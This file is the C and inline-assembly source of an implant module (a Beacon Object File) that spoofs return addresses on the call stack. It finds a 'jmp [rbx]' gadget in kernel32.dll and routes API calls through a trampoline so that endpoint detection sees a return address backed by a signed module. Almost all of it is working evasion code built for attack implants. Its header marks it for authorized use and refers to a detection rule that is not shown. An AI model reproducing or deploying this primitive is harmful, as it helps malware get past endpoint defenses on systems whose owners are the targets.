/* callstack-spoof.c — ADV-2 call-stack (return-address) spoofing BOF.
 *
 * When an implant calls a sensitive API, EDR often walks the calling thread's
 * stack to answer "who called me?". A frame whose return address points into
 * private/unbacked memory (the classic tell of a BOF/shellcode running in RWX)
 * is a strong signal. This BOF demonstrates the return-address-spoofing
 * primitive that defeats the common "is the immediate caller backed by a loaded
 * module?" heuristic: it invokes a target function through a naked Win64
 * trampoline that plants a *legitimate module* address (a `jmp qword ptr [rbx]`
 * gadget found inside kernel32.dll) as the return address the callee observes,
 * then transparently regains control and returns the real result.
 *
 * It proves correctness in-band by calling two benign functions
 * (GetCurrentProcessId, GetModuleHandleA) both directly and through the spoof
 * and reporting whether the results match — so a lab can confirm the trampoline
 * preserves semantics before trusting it on a real sensitive call.
 *
 * Technique: T1055 (defense evasion via thread call-stack manipulation);
 * single-gadget return-address spoof (see README.md "Rest-gaps" for the honest
 * boundary vs a full unwind-consistent synthetic stack a la SilentMoonwalk).
 *
 * Args: none.
 *
 * AUTHORIZED USE ONLY. Detection: README.md + detection/sigma/callstack_spoof.yml.
 */
#include "bofdefs.h"

#ifdef _WIN32

/* ---------------------------------------------------------------------------
 * The trampoline. Module-level Win64 assembly so the frame accounting is exact
 * and inspectable (`objdump -d` the object). Contract: rcx = spoof_ctx*.
 *
 * Emulates a `call target` via `jmp` so the ONLY return address on the stack is
 * the gadget. Layout at the jmp to `target` (rsp 16-aligned+8, as after a real
 * `call`):  [rsp] = gadget (fake return addr) ; [rsp+8 .. +0x27] = shadow space.
 * target runs, `ret`s to `gadget`, which is `jmp qword ptr [rbx]`; rbx points at
 * a stack slot holding &.Lcs_restore, so control lands at .Lcs_restore, which
 * unwinds our frame and returns to go() with target's RAX intact. rbx is Win64
 * non-volatile, so the callee preserves it across the call.
 * --------------------------------------------------------------------------- */
__asm__(
    ".text\n"
    ".globl spoof_call\n"
    "spoof_call:\n"
    "    pushq %rbp\n"                 /* save non-volatiles we reuse            */
    "    pushq %rbx\n"
    "    pushq %rsi\n"
    "    pushq %rdi\n"                  /* rsp now 16-aligned+8 -> +8*4 = aligned */
    "    movq  %rcx, %rsi\n"           /* rsi = ctx (non-volatile, survives call)*/
    "    leaq  .Lcs_restore(%rip), %rax\n"
    "    pushq %rax\n"                  /* [rsp] = &restore ; rbx will point here */
    "    movq  %rsp, %rbx\n"           /* rbx -> slot holding &restore           */
    "    movq  0x00(%rsi), %rax\n"     /* rax = target                           */
    "    movq  0x08(%rsi), %r11\n"     /* r11 = gadget (jmp [rbx])               */
    "    movq  0x10(%rsi), %rcx\n"     /* a1 -> rcx                              */
    "    movq  0x18(%rsi), %rdx\n"     /* a2 -> rdx                              */
    "    movq  0x20(%rsi), %r8\n"      /* a3 -> r8                               */
    "    movq  0x28(%rsi), %r9\n"      /* a4 -> r9                               */
    "    subq  $0x20, %rsp\n"          /* 32-byte shadow space for the callee    */
    "    pushq %r11\n"                  /* fake return address = gadget           */
    "    jmpq  *%rax\n"                 /* -> target (no extra return addr pushed)*/
    ".Lcs_restore:\n"                   /* gadget's jmp [rbx] lands here; rax=ret  */
    "    addq  $0x28, %rsp\n"          /* drop shadow (0x20) + &restore slot (8) */
    "    popq  %rdi\n"
    "    popq  %rsi\n"
    "    popq  %rbx\n"
    "    popq  %rbp\n"
    "    ret\n"
);

/* Find a `jmp qword ptr [rbx]` (opcode FF 23) inside an executable section of a
 * loaded module. Reads the module's PE headers to bound the scan to real code so
 * the planted return address is genuinely inside signed, module-backed memory. */
static u8 *find_jmp_rbx_gadget(u8 *base) {
    if (!base || base[0] != 'M' || base[1] != 'Z') {
        return 0;
    }
    u32 e_lfanew = *(u32 *)(base + 0x3C);
    u8 *nt = base + e_lfanew;               /* IMAGE_NT_HEADERS ("PE\0\0")        */
    if (nt[0] != 'P' || nt[1] != 'E') {
        return 0;
    }
    u16 nsec    = *(u16 *)(nt + 0x06);       /* FileHeader.NumberOfSections        */
    u16 optSize = *(u16 *)(nt + 0x14);       /* FileHeader.SizeOfOptionalHeader    */
    u8 *sec     = nt + 0x18 + optSize;       /* section table                      */

    for (u16 i = 0; i < nsec; i++) {
        u8 *sh  = sec + (u64)i * 40;         /* IMAGE_SECTION_HEADER is 40 bytes   */
        u32 ch  = *(u32 *)(sh + 0x24);       /* Characteristics                    */
        if (!(ch & 0x20000000u)) {           /* IMAGE_SCN_MEM_EXECUTE              */
            continue;
        }
        u32 va  = *(u32 *)(sh + 0x0C);       /* VirtualAddress                     */
        u32 vs  = *(u32 *)(sh + 0x08);       /* VirtualSize (Misc)                 */
        u8 *p   = base + va;
        for (u32 off = 0; off + 1 < vs; off++) {
            if (p[off] == 0xFF && p[off + 1] == 0x23) {
                return p + off;
            }
        }
    }
    return 0;
}

void go(char *args, int len) {
    (void)args;
    (void)len;

    HMODULE k32 = KERNEL32$GetModuleHandleA("kernel32.dll");
    if (!k32) {
        BeaconPrintf(CALLBACK_ERROR, "GetModuleHandleA(kernel32) failed");
        return;
    }

    u8 *gadget = find_jmp_rbx_gadget((u8 *)k32);
    if (!gadget) {
        BeaconPrintf(CALLBACK_ERROR, "no `jmp [rbx]` (FF 23) gadget found in kernel32.dll");
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "gadget (jmp [rbx]) @ kernel32+0x%llx",
                 (u64)((u8 *)gadget - (u8 *)k32));

    /* --- 0-arg self-check: GetCurrentProcessId ---------------------------- */
    FARPROC pGetPid = KERNEL32$GetProcAddress(k32, "GetCurrentProcessId");
    if (pGetPid) {
        spoof_ctx c;
        for (u64 i = 0; i < sizeof(c); i++) ((u8 *)&c)[i] = 0;
        c.target = (void *)pGetPid;
        c.gadget = (void *)gadget;
        u64 spoofed = spoof_call(&c);
        u64 direct  = (u64)KERNEL32$GetCurrentProcessId();
        BeaconPrintf(CALLBACK_OUTPUT,
                     "GetCurrentProcessId  spoofed=%llu direct=%llu match=%s",
                     spoofed, direct, (spoofed == direct) ? "yes" : "NO");
    }

    /* --- 1-arg self-check: GetModuleHandleA("ntdll.dll") ------------------ */
    FARPROC pGMH = KERNEL32$GetProcAddress(k32, "GetModuleHandleA");
    if (pGMH) {
        spoof_ctx c;
        for (u64 i = 0; i < sizeof(c); i++) ((u8 *)&c)[i] = 0;
        c.target = (void *)pGMH;
        c.gadget = (void *)gadget;
        c.a1     = (u64) "ntdll.dll";
        u64 spoofed = spoof_call(&c);
        u64 direct  = (u64)KERNEL32$GetModuleHandleA("ntdll.dll");
        BeaconPrintf(CALLBACK_OUTPUT,
                     "GetModuleHandleA(ntdll) spoofed=0x%llx direct=0x%llx match=%s",
                     spoofed, direct, (spoofed == direct) ? "yes" : "NO");
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "call-stack spoof primitive ready: route a sensitive call through "
                 "spoof_call() to present a kernel32-backed return address.");
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
